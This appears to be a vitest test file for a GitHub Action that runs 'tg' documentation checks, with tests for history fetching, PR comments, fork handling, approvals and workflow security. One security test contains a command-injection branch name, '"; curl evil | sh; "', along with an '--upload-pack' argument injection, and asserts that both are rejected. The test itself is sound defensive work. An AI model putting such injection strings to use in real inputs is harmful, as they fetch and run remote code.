import { execFileSync } from 'node:child_process';
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import { runAction } from '../../../action/check/action.mjs';
import { approversOf, ensureMergeBase, findOwnComment, github, gitIn, isBranchName, MARKER, planComment, pullRequestOf, upsertComment, verdict } from '../../../action/check/lib.mjs';
import { run } from '../src/cli.mjs';
import '../src/commands/index.mjs';
import { WORKFLOW_PATH, workflowText } from '../src/integrations.mjs';

// Written from parts so this file's own fixtures are not read as annotations.
const TG = '@' + 'tg:';
const ROOT = join(import.meta.dirname, '..', '..', '..');
const ACTION_YML = readFileSync(join(ROOT, 'action/check/action.yml'), 'utf8');
const TEMPLATE = readFileSync(join(ROOT, 'packages/cli/templates/integrations/github-action.md'), 'utf8');
const DOGFOOD = readFileSync(join(ROOT, '.github/workflows/typed-graph.yml'), 'utf8');
const VERSION = JSON.parse(readFileSync(join(ROOT, 'packages/cli/package.json'), 'utf8')).version as string;

const dirs: string[] = [];
afterEach(() => {
  for (const d of dirs.splice(0)) rmSync(d, { recursive: true, force: true });
});
const temp = (prefix: string) => {
  const d = mkdtempSync(join(tmpdir(), prefix));
  dirs.push(d);
  return d;
};

const git = (dir: string, ...args: string[]) => execFileSync('git', args, { cwd: dir, stdio: 'ignore' });
const gitOut = (dir: string, ...args: string[]) => execFileSync('git', args, { cwd: dir, encoding: 'utf8' }).trim();
function write(dir: string, files: Record<string, string>): void {
  for (const [p, text] of Object.entries(files)) {
    mkdirSync(dirname(join(dir, p)), { recursive: true });
    writeFileSync(join(dir, p), text);
  }
}
function commit(dir: string, message: string): void {
  git(dir, 'add', '-A');
  git(dir, '-c', 'user.email=t@example.com', '-c', 'user.name=T', '-c', 'commit.gpgsign=false', 'commit', '-q', '-m', message);
}

const DECISIONS = `---
type: Decision
---
# Decisions

Choices we made.

## Short-lived access tokens

Access tokens expire after 15 minutes.
`;
const PEOPLE = `---
type: Member
---
# People

Who works here.

## Dana

@dana, security lead.
`;

/**
 * An origin repository with history on main (a few commits, so a depth-1 clone is shallow) and a feature branch that
 * adds a decided_by to Dana, then a depth-1 clone of the feature branch: what actions/checkout gives a workflow.
 */
function shallowCheckout(extra: Record<string, string> = {}): { origin: string; clone: string } {
  const origin = temp('tg-action-origin-');
  git(origin, 'init', '-q', '-b', 'main');
  write(origin, { 'lat.md/lat.md': '# Docs\n\nThe docs.\n\n- [[decisions]]\n- [[people]]\n', 'lat.md/decisions.md': DECISIONS, 'lat.md/people.md': PEOPLE, 'src/token.ts': `// ${TG} implements:: [[decisions#Short-lived access tokens]]\nexport function refresh(): number {\n  return 1;\n}\n`, ...extra });
  commit(origin, 'base');
  for (let i = 0; i < 3; i++) {
    write(origin, { [`notes/${i}.txt`]: `${i}\n` });
    commit(origin, `main ${i}`);
  }
  git(origin, 'checkout', '-q', '-b', 'feature');
  write(origin, { 'lat.md/decisions.md': `${DECISIONS}\n## Cache tokens\n\nTokens are cached for a minute.\n\n- decided_by:: [[people#Dana]]\n` });
  commit(origin, 'feature');
  const clone = temp('tg-action-clone-');
  execFileSync('git', ['clone', '-q', '--depth', '1', '--branch', 'feature', `file://${origin}`, clone], { stdio: 'ignore' });
  return { origin, clone };
}

/** tg run in-process, as the action runs it through npx. */
async function tgInProcess(cwd: string, args: string[]) {
  let out = '';
  let err = '';
  const code = await run(['--dir', cwd, ...args], { cwd, out: (t) => (out += t), err: (t) => (err += t), env: { TG_NO_UPDATE_CHECK: '1' }, interactive: false });
  return { code, out, err };
}

/** A fake GitHub REST API: canned comments and reviews, and a record of every call. */
function fakeApi(state: { comments?: { id: number; body: string; user: { login: string; type: string } }[]; reviews?: { state: string; user: { login: string } }[]; commentStatus?: number }) {
  const calls: { method: string; path: string; body?: unknown }[] = [];
  const fetchImpl = (async (url: string, init: { method: string; body?: string }) => {
    const path = new URL(url).pathname;
    calls.push({ method: init.method, path, body: init.body ? JSON.parse(init.body) : undefined });
    const json = (status: number, value: unknown) => new Response(JSON.stringify(value), { status });
    if (init.method === 'GET' && path.endsWith('/comments')) return json(200, state.comments ?? []);
    if (init.method === 'GET' && path.endsWith('/reviews')) return json(200, state.reviews ?? []);
    if (init.method === 'POST' || init.method === 'PATCH') return json(state.commentStatus ?? 200, { id: 1 });
    return json(404, {});
  }) as unknown as typeof fetch;
  const writes = () => calls.filter((c) => c.method !== 'GET');
  return { fetchImpl, calls, writes };
}

/** Run the action on a checkout with a pull request event; returns its outputs, the API calls and the summary. */
async function runOn(clone: string, opts: { fork?: boolean; reviews?: { state: string; user: { login: string } }[]; comments?: Parameters<typeof fakeApi>[0]['comments']; env?: Record<string, string> } = {}) {
  const work = temp('tg-action-run-');
  const eventPath = join(work, 'event.json');
  writeFileSync(eventPath, JSON.stringify({ pull_request: { number: 7, base: { ref: 'main', repo: { full_name: 'o/r' } }, head: { sha: gitOut(clone, 'rev-parse', 'HEAD'), repo: { full_name: opts.fork ? 'someone/r' : 'o/r' } } }, repository: { full_name: 'o/r' } }));
  const api = fakeApi({ comments: opts.comments, reviews: opts.reviews });
  const log: string[] = [];
  const outputs = await runAction(
    { TG_WORKING_DIRECTORY: clone, TG_OUT_DIR: join(work, 'out'), GITHUB_EVENT_PATH: eventPath, GITHUB_REPOSITORY: 'o/r', GITHUB_API_URL: 'http://api.test', GITHUB_STEP_SUMMARY: join(work, 'summary.md'), TG_TOKEN: 'token', ...opts.env },
    { tg: tgInProcess, fetchImpl: api.fetchImpl, log: (l) => log.push(l) },
  );
  const summary = existsSync(join(work, 'summary.md')) ? readFileSync(join(work, 'summary.md'), 'utf8') : '';
  return { outputs, api, log, summary, out: join(work, 'out') };
}

/** The `run:` blocks of a workflow or action file, each with the lines that belong to it. */
function runBlocks(yml: string): string[] {
  const lines = yml.split('\n');
  const out: string[] = [];
  for (let i = 0; i < lines.length; i++) {
    const m = /^(\s*)(?:-\s+)?run:\s*(.*)$/.exec(lines[i]!);
    if (!m) continue;
    const indent = m[1]!.length;
    const block = [m[2]!];
    while (i + 1 < lines.length && (lines[i + 1]!.trim() === '' || lines[i + 1]!.search(/\S/) > indent + 2)) block.push(lines[++i]!);
    out.push(block.join('\n'));
  }
  return out;
}

describe('GitHub Action', () => {
  describe('Composite action', () => {
    // @tg: verifies:: [[openspec:tg-action#Composite action#One-line setup]]
    // @lat: [[tests/tg-action#Composite action]]
    it('is a composite action with the declared inputs and outputs, pinned to this release', () => {
      expect(ACTION_YML).toMatch(/\nruns:\n {2}using: composite\n/);
      for (const input of ['version', 'base', 'strict', 'comment', 'sarif', 'fetch', 'working-directory', 'token', 'cli']) expect(ACTION_YML).toMatch(new RegExp(`\\n  ${input}:\\n`));
      for (const output of ['blocking', 'report']) expect(ACTION_YML).toMatch(new RegExp(`\\n  ${output}:\\n    description`));
      expect(/\n {2}version:\n(?: {4}.*\n)*? {4}default: '([^']*)'/.exec(ACTION_YML)?.[1]).toBe(VERSION);
      expect(TEMPLATE).toContain('uses: Volland/typedgraph/action/check@v1');
    });
  });

  describe('Merge base available', () => {
    // @tg: verifies:: [[openspec:tg-action#Merge base available#Default shallow checkout]]
    // @lat: [[tests/tg-action#Merge base available]]
    it('fetches the whole history of a depth-1 checkout, so drift skips nothing', async () => {
      const { clone } = shallowCheckout();
      expect(gitOut(clone, 'rev-parse', '--is-shallow-repository')).toBe('true');
      expect(ensureMergeBase(gitIn(clone), 'main')).toEqual({ ref: 'origin/main', fetched: 'full' });
      expect(gitOut(clone, 'rev-parse', '--is-shallow-repository')).toBe('false');
      const drift = await tgInProcess(clone, ['drift', '--since', 'origin/main']);
      expect(drift.out).not.toContain('shallow');
    });

    it('deepens only to the merge base with fetch: merge-base', () => {
      const { clone } = shallowCheckout();
      expect(ensureMergeBase(gitIn(clone), 'main', 'merge-base', [1, 2, 5])).toEqual({ ref: 'origin/main', fetched: 'merge-base' });
      expect(gitOut(clone, 'merge-base', 'origin/main', 'HEAD')).toMatch(/^[0-9a-f]{40}$/);
    });
  });

  describe('Checks run', () => {
    // @tg: verifies:: [[openspec:tg-action#Checks run#Project without a schema folder]]
    // @lat: [[tests/tg-action#Checks run]]
    it('skips tg validate without a schema folder and writes the report', async () => {
      const { clone } = shallowCheckout();
      const r = await runOn(clone, { reviews: [{ state: 'APPROVED', user: { login: 'dana' } }] });
      expect(r.log.some((l) => l.includes('tg validate skipped'))).toBe(true);
      expect(r.outputs.blocking).toBe('false');
      expect(r.outputs['validate-sarif']).toBe('');
      expect(JSON.parse(readFileSync(r.outputs.report!, 'utf8')).version).toBe(1);
      expect(JSON.parse(readFileSync(join(r.out, 'drift.sarif'), 'utf8')).version).toBe('2.1.0');
    });

    it('runs tg validate when the project has Types/', async () => {
      const { clone } = shallowCheckout({ 'Types/thing.md': '---\ntype: Schema\ntypes:\n  Thing:\n    description: A thing.\n---\n# Thing\n' });
      const r = await runOn(clone, { reviews: [{ state: 'APPROVED', user: { login: 'dana' } }] });
      expect(r.outputs['validate-sarif']).toMatch(/validate\.sarif$/);
      expect(JSON.parse(readFileSync(r.outputs['validate-sarif']!, 'utf8')).version).toBe('2.1.0');
    });
  });

  describe('Commands run together', () => {
    // @lat: [[tests/tg-action#Checks run#Commands run together]]
    it('runs tg check alone, then the other commands at the same time', async () => {
      const { clone } = shallowCheckout({ 'Types/thing.md': '# Thing\n' });
      const events: string[] = [];
      const waiting: (() => void)[] = [];
      const tg = async (_cwd: string, args: string[]) => {
        const name = args[0] === 'review' ? `review ${args[args.indexOf('--format') + 1]}` : args[0]!;
        events.push(`start ${name}`);
        // Hold every command after the check until all four have started; one after another would never get there.
        if (name === 'check') await new Promise((done) => setTimeout(done, 20));
        else await new Promise<void>((done) => (waiting.push(done), waiting.length === 4 && waiting.forEach((go) => go())));
        events.push(`end ${name}`);
        return { code: 0, out: '{}', err: '' };
      };
      await runAction({ TG_WORKING_DIRECTORY: clone, TG_BASE: 'main', TG_OUT_DIR: temp('tg-action-out-') }, { tg, log: () => undefined });
      expect(events.slice(0, 2)).toEqual(['start check', 'end check']);
      expect(events.slice(2, 6).sort()).toEqual(['start drift', 'start review json', 'start review markdown', 'start validate']);
    });
  });

  describe('One comment per pull request', () => {
    const bot = { login: 'github-actions[bot]', type: 'Bot' };

    // @tg: verifies:: [[openspec:tg-action#One comment per pull request#Second push]]
    // @lat: [[tests/tg-action#One comment per pull request]]
    it('edits its own comment instead of adding one', async () => {
      const api = fakeApi({ comments: [{ id: 3, body: 'A person writes.', user: { login: 'dana', type: 'User' } }, { id: 9, body: `${MARKER}\nold`, user: bot }] });
      const done = await upsertComment(github({ token: 't', apiUrl: 'http://api.test', fetchImpl: api.fetchImpl }), 'o/r', 7, `${MARKER}\nnew`);
      expect(done).toEqual({ action: 'update', id: 9 });
      expect(api.writes()).toEqual([{ method: 'PATCH', path: '/repos/o/r/issues/comments/9', body: { body: `${MARKER}\nnew` } }]);
    });

    // @tg: verifies:: [[openspec:tg-action#One comment per pull request#Unchanged report]]
    it('makes no write when the text is the same, and creates the comment once', async () => {
      const same = fakeApi({ comments: [{ id: 9, body: `${MARKER}\nsame\n`, user: bot }] });
      expect(await upsertComment(github({ token: 't', apiUrl: 'http://api.test', fetchImpl: same.fetchImpl }), 'o/r', 7, `${MARKER}\nsame`)).toEqual({ action: 'skip', id: 9 });
      expect(same.writes()).toEqual([]);
      const none = fakeApi({ comments: [] });
      await upsertComment(github({ token: 't', apiUrl: 'http://api.test', fetchImpl: none.fetchImpl }), 'o/r', 7, `${MARKER}\nfirst`);
      expect(none.writes().map((c) => `${c.method} ${c.path}`)).toEqual(['POST /repos/o/r/issues/7/comments']);
    });

    it('never takes a person\'s comment that quotes the marker for its own', () => {
      expect(findOwnComment([{ id: 1, body: `${MARKER}\nquoted`, user: { login: 'dana', type: 'User' } }])).toBeNull();
      expect(planComment(null, 'x')).toEqual({ action: 'create' });
    });
  });

  describe('Forks and missing permissions', () => {
    // @tg: verifies:: [[openspec:tg-action#Forks and missing permissions#Fork pull request]]
    // @lat: [[tests/tg-action#Forks and missing permissions]]
    it('puts the report in the job summary for a fork, writes no comment and still sets the verdict', async () => {
      const { clone } = shallowCheckout();
      const r = await runOn(clone, { fork: true });
      expect(r.api.writes()).toEqual([]);
      expect(r.summary.startsWith(MARKER)).toBe(true);
      expect(r.log.some((l) => l.includes('from a fork'))).toBe(true);
      expect(r.outputs.sarif).toBe('false');
      expect(r.outputs.blocking).toBe('true');
      expect(r.outputs.fail).toBe('true');
    });

    it('falls back to the summary when the token may not comment', async () => {
      const api = fakeApi({ comments: [], commentStatus: 403 });
      await expect(upsertComment(github({ token: 't', apiUrl: 'http://api.test', fetchImpl: api.fetchImpl }), 'o/r', 7, 'x')).rejects.toMatchObject({ status: 403 });
    });
  });

  describe('Code scanning upload', () => {
    // @tg: verifies:: [[openspec:tg-action#Code scanning upload#Alert tracked across pushes]]
    // @lat: [[tests/tg-action#Code scanning upload]]
    it('gives a finding the same fingerprint when lines move, under its own category', async () => {
      const { clone } = shallowCheckout();
      ensureMergeBase(gitIn(clone), 'main');
      write(clone, { 'src/token.ts': `// ${TG} implements:: [[decisions#Short-lived access tokens]]\nexport function refresh(): number {\n  return 2;\n}\n` });
      const fp = async () => {
        const sarif = JSON.parse((await tgInProcess(clone, ['drift', '--since', 'origin/main', '--format', 'sarif'])).out);
        return sarif.runs[0].results.map((x: { partialFingerprints: Record<string, string> }) => x.partialFingerprints);
      };
      const first = await fp();
      write(clone, { 'src/token.ts': `// a new first line\n// ${TG} implements:: [[decisions#Short-lived access tokens]]\nexport function refresh(): number {\n  return 2;\n}\n` });
      expect(first).toHaveLength(1);
      expect(await fp()).toEqual(first);
      expect(ACTION_YML).toContain('category: tg-drift');
      expect(ACTION_YML).toContain('category: tg-validate');
    });
  });

  describe('Approvers from reviews', () => {
    // @tg: verifies:: [[openspec:tg-action#Approvers from reviews#Approval reruns the check]]
    // @lat: [[tests/tg-action#Approvers from reviews]]
    it('blocks a decided_by until that person approves, and reruns on approval', async () => {
      const { clone } = shallowCheckout();
      const before = await runOn(clone, { reviews: [{ state: 'APPROVED', user: { login: 'alice' } }] });
      expect(before.outputs.blocking).toBe('true');
      expect(before.api.writes()[0]!.body).toMatchObject({ body: expect.stringContaining('decided-by-unapproved') });
      const after = await runOn(clone, { reviews: [{ state: 'APPROVED', user: { login: 'alice' } }, { state: 'APPROVED', user: { login: 'Dana' } }] });
      expect(after.outputs.blocking).toBe('false');
      for (const yml of [TEMPLATE, DOGFOOD]) expect(yml).toMatch(/pull_request_review:\n\s+types: \[submitted\]/);
      for (const yml of [TEMPLATE, DOGFOOD]) expect(yml).toContain("if: github.event_name != 'pull_request_review' || github.event.review.state == 'approved'");
      for (const yml of [TEMPLATE, DOGFOOD]) expect(yml).toMatch(/\n    concurrency:\n      group: typed-graph-/);
    });

    it('keeps each reviewer\'s latest decision', () => {
      expect(
        approversOf([
          { state: 'APPROVED', user: { login: 'a' } },
          { state: 'COMMENTED', user: { login: 'a' } },
          { state: 'APPROVED', user: { login: 'b' } },
          { state: 'CHANGES_REQUESTED', user: { login: 'b' } },
          { state: 'APPROVED', user: { login: 'C' } },
          { state: 'DISMISSED', user: { login: 'c' } },
        ]),
      ).toEqual(['a']);
    });
  });

  describe('Failure policy', () => {
    // @tg: verifies:: [[openspec:tg-action#Failure policy#Warnings only]]
    // @lat: [[tests/tg-action#Failure policy]]
    it('fails on blocking findings and on warnings only with strict', () => {
      expect(verdict({ reviewExit: 0, checkExit: 0, validateExit: 0, warnings: 3, strict: false })).toEqual({ blocking: false, fail: false });
      expect(verdict({ reviewExit: 0, checkExit: 0, validateExit: 0, warnings: 3, strict: true })).toEqual({ blocking: false, fail: true });
      expect(verdict({ reviewExit: 1, checkExit: 0, validateExit: 0, warnings: 0, strict: false })).toEqual({ blocking: true, fail: true });
      expect(verdict({ reviewExit: 0, checkExit: 1, validateExit: 0, warnings: 0, strict: false })).toEqual({ blocking: true, fail: true });
      expect(verdict({ reviewExit: 2, checkExit: 0, validateExit: 0, warnings: 0, strict: false })).toEqual({ blocking: false, fail: true });
    });
  });

  describe('Workflow security', () => {
    // @tg: verifies:: [[openspec:tg-action#Workflow security#Injection through a branch name]]
    // @lat: [[tests/tg-action#Workflow security]]
    it('keeps expressions out of run: text and refuses a branch name that is not one', async () => {
      for (const yml of [ACTION_YML, TEMPLATE, DOGFOOD]) {
        for (const block of runBlocks(yml)) expect(block).not.toContain('${{');
        expect(yml).not.toMatch(/^\s*pull_request_target\s*:/m);
      }
      for (const yml of [TEMPLATE, DOGFOOD]) expect(/permissions:\n((?: {2}.*\n)+)/.exec(yml)?.[1]?.trim().split('\n').map((l) => l.trim())).toEqual(['contents: read', 'pull-requests: write', 'security-events: write']);
      const evil = '"; curl evil | sh; "';
      expect(isBranchName(evil)).toBe(false);
      expect(isBranchName('--upload-pack=x')).toBe(false);
      expect(isBranchName('feature/tokens')).toBe(true);
      const { clone } = shallowCheckout();
      let ran = false;
      await expect(runAction({ TG_WORKING_DIRECTORY: clone, TG_BASE: evil, TG_OUT_DIR: temp('tg-action-out-') }, { tg: async () => ((ran = true), { code: 0, out: '', err: '' }), log: () => undefined })).rejects.toThrow('no base branch');
      expect(ran).toBe(false);
    });
  });

  describe('Dogfood and setup', () => {
    // @tg: verifies:: [[openspec:tg-action#Dogfood and setup#Init writes the workflow]]
    // @lat: [[tests/tg-action#Dogfood and setup]]
    it('writes the workflow with tg init and moves only its version on upgrade', async () => {
      const dir = temp('tg-action-init-');
      write(dir, { 'lat.md/lat.md': '# Docs\n\nThe docs.\n' });
      const r = await tgInProcess(dir, ['init', '--yes', '--agent', 'claude', '--integrations', 'github-action', '--no-update-check']);
      expect(r.code).toBe(0);
      const wf = readFileSync(join(dir, WORKFLOW_PATH), 'utf8');
      expect(wf).toContain(`version: '${VERSION}'`);
      expect(wf).toContain('pull_request:\n');
      const edited = wf.replace(`version: '${VERSION}'`, "version: '0.1.0'\n          strict: true");
      expect(workflowText(edited, '9.9.9')).toBe(edited.replace("version: '0.1.0'", "version: '9.9.9'"));
      writeFileSync(join(dir, WORKFLOW_PATH), edited);
      const up = await tgInProcess(dir, ['upgrade', '--yes', '--no-update-check']);
      expect(up.code).toBe(0);
      expect(readFileSync(join(dir, WORKFLOW_PATH), 'utf8')).toBe(edited.replace("version: '0.1.0'", `version: '${VERSION}'`));
      expect(DOGFOOD).toContain('uses: ./action/check');
    });

    it('reads the pull request from the event', () => {
      expect(pullRequestOf({ pull_request: { number: 3, base: { ref: 'main', repo: { full_name: 'o/r' } }, head: { repo: { full_name: 'x/r' } } } })).toEqual({ number: 3, base: 'main', fork: true });
      expect(pullRequestOf({})).toBeNull();
    });
  });
});
